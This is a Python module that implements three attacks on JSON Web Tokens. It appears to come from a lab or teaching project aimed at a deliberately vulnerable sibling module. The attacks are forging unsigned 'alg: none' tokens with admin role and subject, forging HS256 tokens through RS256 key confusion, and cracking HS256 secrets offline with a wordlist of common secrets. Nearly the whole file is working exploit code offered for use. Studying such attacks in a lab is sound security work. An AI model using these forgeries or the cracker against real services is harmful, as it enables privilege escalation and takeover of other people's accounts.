"""The three attacks, written as an attacker would: each takes only what an attacker has.

- forge_none:            nothing but a token they were given (or none at all).
- forge_key_confusion:   the server's RSA public key, which is public by design.
- crack_hs256:           one token signed with the secret, plus a wordlist. Fully offline:
                         the server never sees a single guess, so rate limiting cannot help.
"""
import hashlib
import hmac
import json

from .vulnerable import b64url_decode, b64url_encode, sign_hs256, unsigned


def claims_of(token: str) -> dict:
    return json.loads(b64url_decode(token.split(".")[1]))


def escalate(claims: dict) -> dict:
    return {**claims, "role": "admin", "sub": "admin"}


def forge_none(token: str, alg_spelling: str = "none") -> str:
    return unsigned(escalate(claims_of(token)), alg_spelling)


def forge_key_confusion(token: str, server_public_pem: bytes) -> str:
    """Sign with HS256, using the public key PEM bytes as the HMAC secret."""
    return sign_hs256(escalate(claims_of(token)), server_public_pem)


def crack_hs256(token: str, wordlist) -> bytes | None:
    header_b64, payload_b64, sig_b64 = token.split(".")
    signing_input = f"{header_b64}.{payload_b64}".encode()
    target = b64url_decode(sig_b64)
    for word in wordlist:
        candidate = word.encode() if isinstance(word, str) else word
        if hmac.compare_digest(hmac.new(candidate, signing_input, hashlib.sha256).digest(), target):
            return candidate
    return None


# A tiny stand-in for rockyou.txt or the jwt-secrets lists that hashcat (mode 16500) and
# jwt_tool use. Real lists have millions of entries and still finish in seconds.
WORDLIST = ["123456", "password", "secret", "jwt", "changeme", "admin", "qwerty", "letmein",
            "your-256-bit-secret", "supersecret", "s3cr3t", "secretkey", "jwt_secret", "test",
            "development", "shop-secret-2026"]

__all__ = ["claims_of", "forge_none", "forge_key_confusion", "crack_hs256", "WORDLIST", "b64url_encode"]
